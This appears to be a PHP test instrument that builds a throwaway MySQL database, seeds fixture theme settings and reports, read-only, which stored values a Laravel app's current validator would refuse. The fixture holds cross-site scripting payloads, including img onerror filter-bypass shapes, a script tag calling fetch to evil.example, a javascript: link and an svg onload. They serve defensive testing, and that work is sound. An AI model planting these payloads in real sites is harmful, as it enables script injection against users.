#!/usr/bin/env php
<?php

/**
 * `GAP-392`, THE RETRO-VALIDATION LIMB -- WHICH STORED THEME SETTINGS WOULD THE CURRENT RULE REFUSE?
 * =================================================================================================
 *
 * `App\Support\Theme\ThemeSettingValidator` gates WRITES and never retro-validates. `J43`'s `T`
 * disposition rests 71 raw-print sites on *"refused at the writer"*, which is true of writes made
 * SINCE the validator landed and is an unmeasured claim on any database that predates it. This
 * instrument turns that unbounded claim into a number for one corpus.
 *
 * SO THE DISPOSITION SHOULD READ, VERBATIM AND ON ONE LINE SO IT CAN BE COPIED:
 *
 *     refused at the writer for writes made since the validator landed
 *
 * in `UnescapedOutputCensusTest::DISPOSITIONS` entry `T` and in BOTH occurrences in
 * `docs/security/J43-OUTPUT-ESCAPING-CENSUS.md`. **THAT WORDING IS NOT APPLIED.** Those two files
 * belong to the `J43` disposition-`M` lane, which is editing them; the change was made here, then
 * reverted on the integrator's instruction, and handed over rather than merged from two places at
 * once. `Tests\Support\Security\ThemeSettingRetroSweep`'s own docblock carries the full handoff.
 *
 * Offered *report only*, *sweep and remediate in one pass*, and *leave it time-bounded*, the owner
 * chose **report only** on 2026-11-30. That is the same posture as `J30`'s standing instruction,
 * *"measure first, then enforce"*: the size of the gap is countable before anything is changed, and
 * report-only is the feature rather than the limitation.
 *
 * ## WRITES NOTHING
 *
 * Not a repair, not a normalisation, not a "safe" backfill, not a log row. Remediation of a corpus
 * that measures non-zero is a DATA MIGRATION and the owner has not authorised one.
 *
 * And that is ENFORCED, not promised. The corpus is read through
 * `Tests\Support\Security\ReadOnlyPdoConnection`, which
 *
 *   - whitelists the SQL verbs a read needs and refuses everything else BY DEFAULT, including a
 *     verb that does not exist yet -- a list of dangerous verbs is always short by the one nobody
 *     thought of, so the safe set is the one enumerated;
 *   - narrows `PRAGMA` to read-only pragma NAMES with no setting argument in either spelling, and
 *     `EXPLAIN` to what is itself a read -- both were holes in its first draft, and
 *     `PRAGMA query_only = 0` undoes the latch below;
 *   - refuses a second statement after a semicolon, and `SELECT ... INTO OUTFILE`;
 *   - LATCHES THE DRIVER: `SET SESSION TRANSACTION READ ONLY` on MySQL. So a write that got past
 *     the statement guard would still be refused by the server, and a write reached by reflecting
 *     into the handle is refused too -- driven in `ThemeSettingRetroSweepTest`.
 *
 * The handle's own latch is PRINTED in the report, in its own words, so the run states what was
 * protecting the corpus rather than asserting it.
 *
 * ## NEVER POINTED AT PRODUCTION
 *
 * The platform rules forbid production access entirely, and no production host, user, database name
 * or connection string appears in this file or in anything it reads. The database name must contain
 * `verify` -- the sibling scripts' own convention -- and the run ABORTS otherwise, before it
 * connects. A sweep that has not read a corpus makes no claim about that corpus, and the report
 * says so in those words.
 *
 * ## PRECONDITIONS, stated so a failure is not mistaken for a defect
 *
 *   - a reachable MySQL 8 / MariaDB with an account that may CREATE and DROP a database;
 *   - credentials from the environment: `RETRO_MYSQL_SOCKET`, `RETRO_MYSQL_HOST`,
 *     `RETRO_MYSQL_PORT`, `RETRO_MYSQL_USERNAME`, `RETRO_MYSQL_PASSWORD`, defaulting to root on
 *     127.0.0.1:3306 with no password. On a stock Ubuntu MySQL 8 the root account uses the
 *     `auth_socket` plugin, so TCP is refused and the UNIX socket is the working path;
 *   - `RETRO_MYSQL_DATABASE` names the database to sweep. Its name must contain `verify`. When it
 *     is unset the script BUILDS its own throwaway database, seeds the fixture corpus below, sweeps
 *     it, and drops it -- which is what it does in this container, because no other corpus exists
 *     here and inventing a figure for one would be worse than the gap.
 *
 * WHY MYSQL AND NOT THE UNIT SUITE. `theme_customizes.value` is `longtext`; the suite runs on SQLite
 * `:memory:` where type affinity hides real MySQL behaviour, which is how `P01-SEC-13` survived. The
 * classification logic is pinned in `tests/Unit/Security/ThemeSettingRetroSweepTest` and is NOT
 * re-asserted here; what can only be established here is that the corpus read, the byte-exact
 * round-trip of a `longtext` value through a strict connection charset, and the MySQL read-only
 * latch all behave as the sweep assumes.
 *
 * Usage:  tests/Support/Security/bin/report-theme-setting-retro-validation-on-mysql.php
 *
 * ## EXIT CODES
 *
 *   0  the sweep ran and the report below is its measured outcome (whatever that outcome was --
 *      a non-zero finding count is a FINDING, not a failure of this script);
 *   1  a check about the INSTRUMENT failed: the read-only handle admitted a write, the corpus was
 *      modified, or a fixture row the sweep must report was not reported;
 *   2  preconditions not met -- no reachable server, or a database name this script refuses.
 */

$root = dirname(__DIR__, 4);
require $root . '/vendor/autoload.php';

/*
 * THE APPLICATION IS BOOTED, AND IT IS NOT OPTIONAL. `ThemeFieldCatalog` reads each theme's
 * `theme_json` through `base_path()`, so the validator cannot answer which fields a theme declares
 * without a container. It is booted for its PATHS, not for its database: the corpus is read through
 * its own PDO handle and this script never touches Laravel's default connection.
 */
$app = require $root . '/bootstrap/app.php';
$app->make(Illuminate\Contracts\Console\Kernel::class)->bootstrap();

use Tests\Support\Security\ReadOnlyPdoConnection;
use Tests\Support\Security\ThemeSettingRetroSweep;

echo "GAP-392 retro-validation sweep -- REPORT ONLY, on a real MySQL\n";
echo str_repeat('=', 97) . "\n\n";

$host = getenv('RETRO_MYSQL_HOST') ?: '127.0.0.1';
$port = (int) (getenv('RETRO_MYSQL_PORT') ?: 3306);
$user = getenv('RETRO_MYSQL_USERNAME') ?: 'root';
$pass = getenv('RETRO_MYSQL_PASSWORD') ?: '';
$named = (string) getenv('RETRO_MYSQL_DATABASE');
$ephemeral = $named === '';
$db = $ephemeral ? 'theme_retro_verify_' . bin2hex(random_bytes(4)) : $named;

/*
 * THE NAME IS CHECKED BEFORE ANYTHING CONNECTS. This is the one control standing between the
 * instrument and a database nobody meant to point it at, and it is deliberately a whitelist on the
 * NAME rather than a blacklist of hosts: a host list is short by the one nobody thought of, and the
 * sibling scripts already established this convention.
 */
if (! str_contains(strtolower($db), 'verify')) {
    echo "PRECONDITION NOT MET: refusing the database name '{$db}'.\n";
    echo "  Its name must contain 'verify'. This instrument reads a THROWAWAY or restored\n";
    echo "  non-production corpus and must never be pointed at a live database -- the platform\n";
    echo "  rules forbid production access, and no production credentials belong in this tree.\n";
    exit(2);
}

$socket = getenv('RETRO_MYSQL_SOCKET') ?: '';
$attempts = [];

foreach ([$socket, '/var/run/mysqld/mysqld.sock', '/run/mysqld/mysqld.sock', '/tmp/mysql.sock'] as $candidate) {
    if ($candidate !== '' && file_exists($candidate)) {
        $attempts[] = ['socket ' . $candidate, "mysql:unix_socket={$candidate}"];
        break;
    }
}

$attempts[] = ["tcp {$host}:{$port}", "mysql:host={$host};port={$port}"];

$admin = null;
$failedConnections = [];

foreach ($attempts as [$label, $dsn]) {
    try {
        $admin = new PDO($dsn, $user, $pass, [
            PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
            PDO::ATTR_EMULATE_PREPARES => false,
        ]);
        $connection = [$label, $dsn];
        echo "connected over {$label}\n";
        break;
    } catch (Throwable $e) {
        $failedConnections[] = "{$label}: " . $e->getMessage();
    }
}

if ($admin === null) {
    echo "PRECONDITION NOT MET: no reachable MySQL as '{$user}'.\n";
    foreach ($failedConnections as $error) {
        echo "  {$error}\n";
    }
    exit(2);
}

echo 'server: ' . $admin->query('SELECT VERSION()')->fetchColumn() . "\n";

$failures = 0;
$checks = 0;
$check = function (string $what, $expected, $actual) use (&$failures, &$checks): void {
    $checks++;
    $ok = $expected === $actual;
    printf("  [%s] %s\n", $ok ? 'PASS' : 'FAIL', $what);

    if (! $ok) {
        $failures++;
        printf("        expected %s, got %s\n", var_export($expected, true), var_export($actual, true));
    }
};

/*
 * THE FIXTURE CORPUS. Only built when this script made its own database: a corpus somebody else
 * put there is read and NOT added to, because an instrument that seeds the thing it measures would
 * be reporting on itself.
 *
 * Every row is here to be found or to be left alone, and the negative controls are the half that
 * matters: a sweep whose detector over-refuses reports a frightening number made of merchant copy.
 */
$fixture = [
    /*
     * --- ROWS THE CURRENT RULE REFUSES ------------------------------------------------------
     *
     * EVERY FIELD NAME HERE IS ONE `stylique` REALLY DECLARES, and the first draft of this fixture
     * got that wrong: `joinus_heading` and `joinus_description` are NOT in its `theme_json`, so
     * seven rows came back refused as *"is not a field this theme declares"* -- a housekeeping
     * refusal that masked the markup refusal each row was there to drive, and shape 2 was found
     * ONCE where the fixture meant twice. A fixture that is refused for the wrong reason proves
     * the detector nothing, which is this project's commonest false reading in another syntax.
     * Measured against `ThemeFieldCatalog::editableFields('stylique')`.
     */
    [7, 'stylique', 'blog_title', '<img src=x onerror=confirm(1)>', 'a handler the rule refused before GAP-392'],
    [7, 'stylique', 'footer_description', '<img src=x/onerror=confirm(1)>', 'GAP-392 shape 1, the solidus separator'],
    [7, 'stylique', 'bestseller_title', '<img alt=">" onerror=confirm(1)>', 'GAP-392 shape 2, a quoted > inside the tag'],
    [8, 'stylique', 'category_title', "<img alt='>' onerror=confirm(1)>", 'GAP-392 shape 2, single-quoted'],
    [8, 'stylique', 'blog_title', '<script>fetch("//evil.example")</script>', 'a tag that can execute'],
    [8, 'stylique', 'footer_description', '<a href="javascript:confirm(1)">x</a>', 'an executable URL scheme'],
    [9, 'stylique', 'category_description', "a\0b", 'a NUL byte'],
    [9, 'stylique', 'slider_repeater',
        '[{"big_text":"<img src=x onerror=confirm(1)>","small_text":"ok"}]',
        'a handler inside a repeater leaf, which only prints through a loop'],

    /*
     * A HOUSEKEEPING REFUSAL, kept deliberately and kept to ONE row: a stored name the theme no
     * longer declares is refused by the current rule, and the owner needs that apart from markup.
     * It is `kind = other` and it must not inflate the markup figure.
     */
    [9, 'stylique', 'a_field_this_theme_no_longer_declares', 'anything', 'a name the theme does not declare'],

    /*
     * A DECLARED FIELD THAT NO RAW-PRINT SITE NAMES, so `REACH_NOT_FOUND` is exercised rather than
     * assumed -- and it is the absence of a FINDING, never the presence of safety.
     */
    [9, 'stylique', 'account_dashboard_title', '<svg onload=print()>', 'markup in a field the J43 census names no raw print for'],

    /*
     * --- NEGATIVE CONTROLS: ordinary stored content that must NOT be reported ----------------
     *
     * This half is the one that matters. A detector that over-refuses reports a frightening total
     * made of merchant copy, and the owner would be deciding on a migration against a figure that
     * is mostly noise. The count of these that come back as findings IS the false-positive count.
     */
    [10, 'stylique', 'footer_description', 'Smart alerts for shoppers', 'ordinary copy containing "alerts"'],
    [10, 'stylique', 'blog_title', 'Get javascript tips weekly', '"javascript" as a word, not a scheme'],
    [10, 'stylique', 'bestseller_title', 'Big data: our approach', 'the phrase "Big data:"'],
    [10, 'stylique', 'category_title', 'metadata: see below', 'the word "metadata:"'],
    [11, 'stylique', 'footer_description', 'Alert & Co, since 1994', 'a trading name with an ampersand'],
    [11, 'stylique', 'blog_title', 'تسوق الآن واحصل على خصم ٢٠٪', 'Arabic merchant copy'],
    [11, 'stylique', 'bestseller_title', '<a href="/x">x</a> one = 1', 'a link followed by prose with an equals sign'],
    [11, 'stylique', 'category_description', '<b>Bold</b> and <i>italic</i>', 'legacy markup that is not executable'],
    [11, 'stylique', 'slider_repeater', '[{"big_text":"Summer sale","small_text":"up to 40% off"}]',
        'a valid repeater whose leaves are ordinary copy'],
    [12, 'stylique', 'footer_description', '', 'an empty stored value'],
    [12, 'stylique', 'login_description', 'مرحبا بك في متجرنا', 'more Arabic copy, in a different field'],
];

$dsn = $connection[1];

if ($ephemeral) {
    $admin->exec("CREATE DATABASE `{$db}` DEFAULT CHARACTER SET utf8mb4 COLLATE utf8mb4_unicode_ci");
    echo "throwaway database: {$db}  (this script created it and will drop it)\n\n";
} else {
    echo "corpus database: {$db}  (read as it stands; nothing is seeded into it)\n\n";
}

try {
    $writable = new PDO($dsn . ";dbname={$db}", $user, $pass, [
        PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
        PDO::ATTR_EMULATE_PREPARES => false,
    ]);
} catch (Throwable $e) {
    /*
     * A NAMED DATABASE THAT IS NOT THERE IS A PRECONDITION, NOT A DEFECT -- and it has to say so in
     * the runner's own vocabulary, or the roster reads an uncaught `PDOException` as this
     * instrument failing.
     */
    echo "PRECONDITION NOT MET: cannot open the corpus database '{$db}'.\n";
    echo '  ' . $e->getMessage() . "\n";
    echo "  Unset RETRO_MYSQL_DATABASE to have this script build, seed, sweep and drop its own.\n";
    exit(2);
}

try {
    if ($ephemeral) {
        /*
         * `value` IS `longtext`, WHICH IS THE WHOLE REASON THIS IS NOT A UNIT TEST. SQLite reports
         * every text column the same way and enforces no length, so a `longtext` round trip, and a
         * value that is not valid UTF-8 going into a utf8mb4 column, can only be established here.
         */
        $writable->exec(
            'CREATE TABLE theme_customizes (
                id BIGINT UNSIGNED NOT NULL AUTO_INCREMENT PRIMARY KEY,
                store_id BIGINT UNSIGNED NOT NULL,
                theme_id VARCHAR(191) NOT NULL,
                name VARCHAR(191) NOT NULL,
                value LONGTEXT NULL
            ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_ci'
        );
        $writable->exec(
            'CREATE TABLE stores (
                id BIGINT UNSIGNED NOT NULL AUTO_INCREMENT PRIMARY KEY,
                theme_id VARCHAR(191) NULL
            ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_ci'
        );

        $insert = $writable->prepare(
            'INSERT INTO theme_customizes (store_id, theme_id, name, value) VALUES (?, ?, ?, ?)'
        );

        foreach ($fixture as [$storeId, $theme, $name, $value, $what]) {
            $insert->execute([$storeId, $theme, $name, $value]);
        }

        /* Only store 7 renders this theme, so only its rows are on an ACTIVE theme. */
        $writable->exec("INSERT INTO stores (id, theme_id) VALUES (7, 'stylique'), (8, 'minimal'), "
            . "(9, 'minimal'), (10, 'minimal'), (11, 'minimal'), (12, 'minimal')");

        echo 'seeded ' . count($fixture) . " fixture rows through a SEPARATE, writable connection\n";
        echo "the sweep is never handed that connection\n\n";
    }

    /* The corpus as it stands, byte-exact, so the "nothing was written" claim can be proved. */
    $before = $writable->query('SELECT id, store_id, theme_id, name, value FROM theme_customizes ORDER BY id')
        ->fetchAll(PDO::FETCH_ASSOC);
    $beforeDigest = hash('sha256', serialize($before));

    $activeThemeByStore = [];
    foreach ($writable->query('SELECT id, theme_id FROM stores')->fetchAll(PDO::FETCH_ASSOC) as $store) {
        $activeThemeByStore[(int) $store['id']] = (string) $store['theme_id'];
    }

    // =============================================================================================
    //  1. THE READ-ONLY HANDLE, ON THIS SERVER. Not inherited from the unit tests: the MySQL latch
    //     is a different mechanism from SQLite's and has to be driven where it runs.
    // =============================================================================================

    echo "THE CORPUS HANDLE\n";

    $corpus = new ReadOnlyPdoConnection(new PDO($dsn . ";dbname={$db}", $user, $pass, [
        PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
        PDO::ATTR_EMULATE_PREPARES => false,
    ]));

    echo '  latch: ' . $corpus->latch() . "\n";
    $check('the handle reports a MySQL session read-only latch',
        true, str_starts_with($corpus->latch(), 'mysql: SET SESSION TRANSACTION READ ONLY'));

    $check('the handle can still READ (or every refusal below is satisfied by a dead handle)',
        count($before), count($corpus->rows('SELECT id FROM theme_customizes')));

    foreach ([
        'an UPDATE' => "UPDATE theme_customizes SET value = 'owned'",
        'a DELETE' => 'DELETE FROM theme_customizes',
        'an INSERT' => "INSERT INTO theme_customizes (store_id, theme_id, name, value) VALUES (1,'t','n','v')",
        'a DDL statement' => 'ALTER TABLE theme_customizes ADD COLUMN owned INT',
        'a TRUNCATE' => 'TRUNCATE TABLE theme_customizes',
        'a transaction' => 'START TRANSACTION',
        'a write stacked behind a read' => "SELECT 1; UPDATE theme_customizes SET value = 'owned'",
        'a SELECT that writes a file' => "SELECT * FROM theme_customizes INTO OUTFILE '/tmp/owned'",
        'the statement that would undo the latch' => 'SET SESSION TRANSACTION READ WRITE',
    ] as $what => $sql) {
        $refusal = null;

        try {
            $corpus->rows($sql);
        } catch (Throwable $e) {
            $refusal = $e->getMessage();
        }

        $check("the handle refuses {$what}, as a read-only violation",
            true, $refusal !== null && str_starts_with($refusal, ReadOnlyPdoConnection::VIOLATION));
    }

    /*
     * AND THE SERVER REFUSES ONE TOO, reached by reflecting into the handle -- the bypass that
     * exists, since the class exposes no accessor. Without this, "read-only" on MySQL would rest
     * entirely on a regex over a string.
     */
    $inner = (new ReflectionProperty(ReadOnlyPdoConnection::class, 'pdo'))->getValue($corpus);
    $driverRefusal = null;

    try {
        $inner->exec("UPDATE theme_customizes SET value = 'owned'");
    } catch (Throwable $e) {
        $driverRefusal = $e->getMessage();
    }

    $check('the SERVER refuses a write reached by reflecting past the guard',
        true, $driverRefusal !== null);
    echo '        driver said: ' . ($driverRefusal ?? '(nothing -- it accepted the write)') . "\n";
    echo "\n";

    // =============================================================================================
    //  2. THE SWEEP
    // =============================================================================================

    $sweep = new ThemeSettingRetroSweep(null, null, $activeThemeByStore);
    $report = $sweep->sweepCorpus($corpus);

    echo ThemeSettingRetroSweep::render($report);

    // =============================================================================================
    //  3. THE CORPUS IS BYTE-IDENTICAL, which is the claim the whole instrument rests on
    // =============================================================================================

    echo "AFTERWARDS\n";

    $after = $writable->query('SELECT id, store_id, theme_id, name, value FROM theme_customizes ORDER BY id')
        ->fetchAll(PDO::FETCH_ASSOC);

    $check('the corpus is byte-identical after the sweep', $beforeDigest, hash('sha256', serialize($after)));
    $check('no row was added or removed', count($before), count($after));

    if ($ephemeral) {
        /*
         * THE FIXTURE'S OWN EXPECTATIONS, so a run that reports zero cannot be mistaken for a clean
         * corpus when it is really a broken detector. A sweep that reports "0 affected" is worthless
         * unless it can report non-zero on a corpus that holds the shapes.
         */
        $expectedRefusals = 10;
        $expectedClean = count($fixture) - $expectedRefusals;

        $check('the fixture\'s refusable rows were all reported', $expectedRefusals, $report['refused']);
        $check('none of the fixture\'s ordinary content was reported (the false-positive count)',
            0, $report['rows'] - $expectedClean - $report['refused'] - count($report['errors']));
        $check('nothing in the fixture was unclassifiable', 0, count($report['errors']));
        $check('GAP-392 shape 1 was found exactly once and named as shape 1',
            1, $report['byShape'][ThemeSettingRetroSweep::SHAPE_SEPARATOR] ?? 0);
        $check('GAP-392 shape 2 was found twice and told apart from shape 1',
            2, $report['byShape'][ThemeSettingRetroSweep::SHAPE_TAG_INTERNALS] ?? 0);
        $check('the housekeeping refusal did not inflate the markup figure',
            1, $report['byReason']['is not a field this theme declares'] ?? 0);
        $check('the repeater leaf was reported, which only a wrapped reason finds',
            1, count(array_filter($report['findings'],
                fn (array $f) => $f['name'] === 'slider_repeater')));
        $check('only store 7\'s rows counted as being on its ACTIVE theme',
            3, $report['onActiveTheme']);
        /*
         * TWO, not one: the undeclared name has no raw-print site either, which is obvious once it
         * is written down and was not when this expectation was first set to 1.
         */
        $check('both fields no raw-print site names reported their reach as NOT FOUND -- the '
            . 'absence of a FINDING, never the presence of safety',
            2, $report['byReach'][ThemeSettingRetroSweep::REACH_NOT_FOUND] ?? 0);
        $check('every other finding was placed at a real raw-print site',
            8, ($report['byReach'][ThemeSettingRetroSweep::REACH_STOREFRONT_NAMED] ?? 0)
                + ($report['byReach'][ThemeSettingRetroSweep::REACH_STOREFRONT_LEAF] ?? 0));
    }
} finally {
    if ($ephemeral) {
        $admin->exec("DROP DATABASE IF EXISTS `{$db}`");
        echo "\nthrowaway database dropped: {$db}\n";
    }
}

echo "\n";
printf("%d checks about the INSTRUMENT, %d failed\n", $checks, $failures);
echo "The finding counts above are the MEASUREMENT and are not a pass or a fail. A non-zero count\n";
echo "is a report for the owner; remediation is a separate decision that has not been taken.\n";

exit($failures === 0 ? 0 : 1);
